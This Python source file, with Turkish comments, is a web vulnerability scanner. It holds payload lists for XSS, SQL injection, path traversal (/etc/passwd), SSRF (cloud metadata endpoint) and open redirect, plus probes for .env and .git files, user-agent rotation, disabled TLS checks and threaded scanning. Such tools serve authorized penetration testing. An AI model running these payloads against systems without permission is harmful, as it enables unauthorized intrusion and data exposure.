# -*- coding: utf-8 -*-
"""Losmanchos - Genel guvenlik tarayici.
Her test turu icin en iyi payload seti + UA rotasyonu + otomatik algilama.
"""
import re
import time
from dataclasses import dataclass, field
from typing import List, Optional

try:
    import requests
    requests.packages.urllib3.disable_warnings()
    HAS_REQUESTS = True
except Exception:
    HAS_REQUESTS = False

# === UA ROTASYONU ===
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (Android 13; Mobile; rv:120.0) Gecko/120.0 Firefox/120.0",
    "curl/8.0.0",
    "",  # bos (requests default)
]

# === PAYLOAD KUTUPHANESI ===
PAYLOADS = {
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "\"><svg/onload=alert(1)>",
        "'><script>alert(1)</script>",
        "<body onload=alert(1)>",
        "javascript:alert(1)",
        "<iframe src=javascript:alert(1)>",
        "<svg/onload=alert(1)>",
        "<details open ontoggle=alert(1)>",
        "\"onmouseover=\"alert(1)",
    ],
    "sqli": [
        "'",
        "''",
        "1'",
        "1' -- -",
        "1' OR '1'='1",
        "1' OR 1=1-- -",
        "1 AND SLEEP(2)-- -",
        "'; WAITFOR DELAY '0:0:2'-- -",
        "1' UNION SELECT NULL-- -",
    ],
    "traversal": [
        "../../etc/passwd",
        "..\\..\\windows\\win.ini",
        "....//....//etc/passwd",
        "%2e%2e%2fetc%2fpasswd",
        "..%2f..%2fetc%2fpasswd",
    ],
    "ssrf": [
        "http://127.0.0.1:80",
        "http://localhost:22",
        "file:///etc/passwd",
        "http://169.254.169.254/latest/meta-data/",
    ],
    "open_redirect": [
        "//example.com",
        "https://example.com",
        "//google.com",
        "/\\example.com",
    ],
}

# === ALGILAMA KALIPLARI ===
SIGNS = {
    "sqli": [
        r"you have an error in your sql syntax",
        r"mysql_fetch", r"ora-\d{5}", r"postgresql error",
        r"warning: mysql", r"unclosed quotation mark",
        r"sqlite.*error", r"odbc.*driver", r"microsoft.*sql",
    ],
    "traversal": [
        r"root:.*:0:0:", r"\[fonts\]", r"\[extensions\]",  # linux/win
        r"DAEMON|nobody|www-data",
    ],
    "ssrf": [
        r"root:.*:0:0:", r"ssh-\d", r"<!DOCTYPE html",  # basit sinyal
    ],
}

@dataclass
class Finding:
    kind: str
    ok: bool
    detail: str
    url: str = ""
    payload: str = ""
    evidence: str = ""
    severity: str = "info"   # critical/high/medium/low/info
    ua_used: str = ""

@dataclass
class ScanResult:
    target: str
    findings: List[Finding] = field(default_factory=list)
    ua_tested: List[str] = field(default_factory=list)
    working_ua: str = ""
    raw_log: List[str] = field(default_factory=list)

    def add(self, f: Finding):
        self.findings.append(f)

    def summary(self) -> str:
        lines = [f"Hedef: {self.target}", f"UA: {self.working_ua or 'default'}"]
        for f in self.findings:
            state = "BULUNDU" if f.ok else "temiz"
            sev = f" [{f.severity}]" if f.ok else ""
            lines.append(f"[{state}]{sev} {f.kind} -> {f.detail}")
        return "\n".join(lines)


class Scanner:
    def __init__(self, target: str, timeout: int = 10, agent_loop=None):
        self.target = target.rstrip("/")
        self.timeout = timeout
        self.agent_loop = agent_loop
        self.result = ScanResult(target=target)
        self.session = requests.Session() if HAS_REQUESTS else None
        if self.session:
            self.session.trust_env = False
        self.timing = None
        self.retry = 1


    def _try_ua(self, path="/"):
        """UA rotasyonu: calisan UA'yi bul."""
        if not self.session:
            return ""
        for ua in UA_POOL:
            try:
                h = {"User-Agent": ua} if ua else {}
                r = self.session.get(self.target + path, headers=h, timeout=self.timeout, verify=False)
                if r.status_code < 500:
                    self.result.working_ua = ua or "(default)"
                    self.result.ua_tested.append(f"{ua[:40] or 'default'} -> {r.status_code}")
                    return ua
            except Exception:
                self.result.ua_tested.append(f"{ua[:40] or 'default'} -> hata")
                continue
        return ""

    def _req(self, path_or_url: str, params=None, method="GET", data=None, headers=None):
        if not self.session:
            return None
        ua = self.result.working_ua
        h = {"User-Agent": ua} if ua and ua != "(default)" else {}
        if headers:
            h.update(headers)
        url = path_or_url if path_or_url.startswith("http") else self.target + path_or_url
        # LLM retry karari (varsayilan 1)
        for attempt in range(self.retry):
            try:
                if method.upper() == "POST":
                    return self.session.post(url, params=params, data=data, headers=h,
                                             timeout=self.timeout, verify=False, allow_redirects=True)
                return self.session.get(url, params=params, headers=h,
                                        timeout=self.timeout, verify=False, allow_redirects=True)
            except Exception as e:
                if attempt == self.retry - 1:
                    return None
                continue
        return None

    def _detect_signs(self, kind: str, text: str) -> str:
        """Metin icinde zafiyet sinyali ara."""
        low = text.lower()
        for pat in SIGNS.get(kind, []):
            m = re.search(pat, low)
            if m:
                idx = max(0, m.start() - 30)
                return text[idx:idx + 150].replace("\n", " ")
        return ""

    def _test_xss_at(self, path: str, param: str, method="GET"):
        """Tek parametrede XSS payload'larini dene."""
        for payload in PAYLOADS["xss"]:
            params = {param: payload}
            r = self._req(path, params=params if method == "GET" else None,
                          method=method, data=params if method == "POST" else None)
            if not r:
                continue
            # Yansima var mi?
            if payload in r.text:
                # Basit context kontrolu
                sev = "medium"
                if "<script>" in payload and "<script>" in r.text:
                    sev = "high"
                idx = r.text.find(payload)
                evidence = r.text[max(0, idx - 50):idx + len(payload) + 50].replace("\n", " ")
                self.result.add(Finding(
                    kind="Reflected XSS", ok=True,
                    detail=f"{method} {path}?{param}=<payload>",
                    url=self.target + path, payload=payload,
                    evidence=evidence, severity=sev,
                    ua_used=self.result.working_ua,
                ))
                return True
        return False

    def scan_xss(self):
        """Reflected XSS: form, GET parametreleri, bilinen yollar."""
        # Bilinen yollari dene
        common_paths = ["/", "/search", "/search.jsp", "/search.php", "/?s=", "/index.php"]
        common_params = ["q", "query", "s", "search", "name", "id", "keyword", "term"]

        tried = False
        for path in common_paths:
            for param in common_params:
                if self._test_xss_at(path, param):
                    tried = True
                    break
            if tried:
                break

        # Form bul (basit HTML parse)
        r = self._req("/")
        if r:
            forms = re.findall(r'<form[^>]*action=["\']?([^"\'\s>]*)["\']?[^>]*>', r.text, re.I)
            inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', r.text, re.I)
            for fpath in forms[:3]:
                for inp in inputs[:5]:
                    if self._test_xss_at(fpath or "/", inp):
                        tried = True

        if not tried:
            self.result.add(Finding(
                kind="Reflected XSS", ok=False,
                detail="denenen parametrelerde yansima yok",
                severity="info", ua_used=self.result.working_ua,
            ))

    def scan_sqli(self):
        """Hata tabanli SQLi."""
        common = [("/search.jsp", "query"), ("/search", "q"), ("/login.jsp", "username"),
                  ("/login", "user"), ("/", "id")]
        found = False
        for path, param in common:
            for payload in PAYLOADS["sqli"][:5]:
                r = self._req(path, params={param: payload})
                if not r:
                    continue
                ev = self._detect_signs("sqli", r.text)
                if ev:
                    self.result.add(Finding(
                        kind="SQL Injection", ok=True,
                        detail=f"GET {path}?{param}=<payload>",
                        url=self.target + path, payload=payload,
                        evidence=ev, severity="high",
                        ua_used=self.result.working_ua,
                    ))
                    found = True
                    break
            if found:
                break
        if not found:
            self.result.add(Finding(
                kind="SQL Injection", ok=False,
                detail="hata tabanli bulgu yok (time-based denenmedi)",
                severity="info", ua_used=self.result.working_ua,
            ))

    def scan_headers(self):
        """Guvenlik basliklari."""
        r = self._req("/")
        if not r:
            self.result.add(Finding(kind="Headers", ok=False, detail="baglanti yok"))
            return
        h = {k.lower(): v for k, v in r.headers.items()}
        wanted = ["x-frame-options", "content-security-policy",
                  "strict-transport-security", "x-content-type-options",
                  "referrer-policy", "permissions-policy"]
        missing = [w for w in wanted if w not in h]
        if missing:
            self.result.add(Finding(
                kind="Guvenlik Basliklari", ok=True,
                detail="Eksik: " + ", ".join(missing),
                url=self.target, severity="low",
                evidence="Server: " + h.get("server", "?"),
                ua_used=self.result.working_ua,
            ))
        else:
            self.result.add(Finding(
                kind="Guvenlik Basliklari", ok=False, detail="tumu mevcut",
                severity="info", ua_used=self.result.working_ua,
            ))

    def scan_dir(self):
        """Pasif dizin/dosya kesfi."""
        probes = ["/robots.txt", "/.git/HEAD", "/backup.zip", "/.env",
                  "/admin/", "/sitemap.xml", "/.htaccess"]
        found = []
        for p in probes:
            r = self._req(p)
            if r and r.status_code == 200 and len(r.text) > 0:
                found.append(f"{p} ({len(r.text)}b)")
        if found:
            self.result.add(Finding(
                kind="Pasif Kesif", ok=True,
                detail="Bulunan: " + ", ".join(found),
                url=self.target, severity="low",
                ua_used=self.result.working_ua,
            ))
        else:
            self.result.add(Finding(
                kind="Pasif Kesif", ok=False, detail="yok",
                severity="info", ua_used=self.result.working_ua,
            ))

    def run(self, kinds=None):
        """Ana giris: istenen test turlerini calistir."""
        if not HAS_REQUESTS:
            self.result.add(Finding(kind="Sistem", ok=False, detail="requests kurulu degil"))
            return self.result

        kinds = kinds or {"xss", "sqli", "headers", "dir"}
        self.result.raw_log.append(f"UA rotasyonu basliyor ({len(UA_POOL)} UA)...")
        self._try_ua("/")

        # Her test turu
        if "headers" in kinds:
            self.scan_headers()
        if "xss" in kinds:
            self.scan_xss()
        if "sqli" in kinds:
            self.scan_sqli()
        if "dir" in kinds:
            self.scan_dir()

        return self.result

# ═══════════════════════════════════════════════════════════
# PARALEL TARAMA + PROGRESS BAR
# ═══════════════════════════════════════════════════════════
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock


class ParallelScanner:
    """Thread pool + canli progress bar ile hizli tarama."""
    def __init__(self, target, timeout=10, agent_loop=None, max_workers=10):
        self.target = target.rstrip("/")
        self.timeout = timeout
        self.agent_loop = agent_loop
        self.max_workers = max_workers
        self.lock = Lock()
        self.result = ScanResult(target=target)
        self.session = None
        if HAS_REQUESTS:
            import requests as _rq
            _rq.packages.urllib3.disable_warnings()
            self.session = _rq.Session()
            self.session.trust_env = False

    def _req(self, path_or_url, params=None, method="GET"):
        if not self.session:
            return None
        url = path_or_url if path_or_url.startswith("http") else self.target + path_or_url
        try:
            if method == "POST":
                return self.session.post(url, params=params, timeout=self.timeout, verify=False, allow_redirects=True)
            return self.session.get(url, params=params, timeout=self.timeout, verify=False, allow_redirects=True)
        except Exception:
            return None

    def _one_xss(self, path, param, payload):
        try:
            r = self._req(path, params={param: payload})
            if r and payload in r.text:
                return (path, param, payload, r.text[:200], True)
        except Exception:
            pass
        return (path, param, payload, "", False)

    def _one_sqli(self, path, param, payload):
        try:
            r = self._req(path, params={param: payload})
            if r:
                low = r.text.lower()
                for pat in SIGNS.get("sqli", []):
                    if re.search(pat, low):
                        return (path, param, payload, r.text[:200], True)
        except Exception:
            pass
        return (path, param, payload, "", False)

    def _one_dir(self, probe):
        try:
            r = self._req(probe)
            if r and r.status_code == 200 and len(r.text) > 0:
                return (probe, f"{len(r.text)}b", True)
        except Exception:
            pass
        return (probe, "", False)

    def _headers(self):
        try:
            r = self._req("/")
            if r:
                h = {k.lower(): v for k, v in r.headers.items()}
                wanted = ["x-frame-options", "content-security-policy",
                          "strict-transport-security", "x-content-type-options",
                          "referrer-policy", "permissions-policy"]
                missing = [w for w in wanted if w not in h]
                return (missing, True)
        except Exception:
            pass
        return ([], False)

    def run(self, kinds=None, show_progress=True):
        kinds = kinds or {"xss", "sqli", "headers", "dir"}
        tasks = []
        if "headers" in kinds:
            tasks.append(("headers", None))
        if "xss" in kinds:
            for path in ["/", "/search", "/?s="]:
                for param in ["q", "query", "s"]:
                    for payload in PAYLOADS["xss"][:5]:
                        tasks.append(("xss", (path, param, payload)))
        if "sqli" in kinds:
            for path, param in [("/", "id"), ("/search", "q")]:
                for payload in PAYLOADS["sqli"][:3]:
                    tasks.append(("sqli", (path, param, payload)))
        if "dir" in kinds:
            for probe in ["/robots.txt", "/.git/HEAD", "/backup.zip", "/.env", "/admin/", "/sitemap.xml"]:
                tasks.append(("dir", probe))

        total = len(tasks)
        found_xss = [0]
        found_sqli = [0]
        found_dir = [0]

        # Progress
        progress = None
        pbar = None
        if show_progress:
            try:
                from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
                progress = Progress(
                    SpinnerColumn(),
                    TextColumn("[bold cyan]{task.description}"),
                    BarColumn(bar_width=25),
                    TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                    TextColumn("({task.completed}/{task.total})"),
                    TimeElapsedColumn(),
                )
                progress.start()
                pbar = progress.add_task("Taranıyor", total=total)
            except Exception:
                progress = None
                pbar = None

        def _run(task):
            kind, arg = task
            if kind == "headers":
                res = self._headers()
                if res[1] and res[0]:
                    with self.lock:
                        self.result.add(Finding(kind="Guvenlik Basliklari", ok=True,
                                                detail="Eksik: " + ", ".join(res[0]),
                                                severity="low"))
                return kind
            if kind == "xss":
                path, param, payload = arg
                path_, p_, pl_, ev, ok = self._one_xss(path, param, payload)
                if ok:
                    with self.lock:
                        found_xss[0] += 1
                        self.result.add(Finding(kind="Reflected XSS", ok=True,
                                                detail=f"GET {path}?{param}",
                                                payload=payload, evidence=ev[:150],
                                                severity="high"))
                return kind
            if kind == "sqli":
                path, param, payload = arg
                path_, p_, pl_, ev, ok = self._one_sqli(path, param, payload)
                if ok:
                    with self.lock:
                        found_sqli[0] += 1
                        self.result.add(Finding(kind="SQL Injection", ok=True,
                                                detail=f"GET {path}?{param}",
                                                payload=payload, evidence=ev[:150],
                                                severity="high"))
                return kind
            if kind == "dir":
                probe, size, ok = self._one_dir(arg)
                if ok:
                    with self.lock:
                        found_dir[0] += 1
                        self.result.add(Finding(kind="Pasif Kesif", ok=True,
                                                detail=f"{probe} ({size})", severity="low"))
                return kind
            return kind

        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            futures = [executor.submit(_run, t) for t in tasks]
            for fut in as_completed(futures):
                try:
                    fut.result(timeout=self.timeout + 5)
                except Exception:
                    pass
                if pbar is not None:
                    try:
                        progress.update(pbar, advance=1)
                    except Exception:
                        pass

        if progress is not None:
            try:
                progress.stop()
            except Exception:
                pass

        # Ozet
        if "xss" in kinds and found_xss[0] == 0:
            self.result.add(Finding(kind="Reflected XSS", ok=False,
                                    detail=f"{sum(1 for t in tasks if t[0]=='xss')} denemede yansima yok",
                                    severity="info"))
        if "sqli" in kinds and found_sqli[0] == 0:
            self.result.add(Finding(kind="SQL Injection", ok=False,
                                    detail=f"{sum(1 for t in tasks if t[0]=='sqli')} denemede hata tabanli bulgu yok",
                                    severity="info"))
        if "dir" in kinds and found_dir[0] == 0:
            self.result.add(Finding(kind="Pasif Kesif", ok=False,
                                    detail="yok", severity="info"))

        return self.result
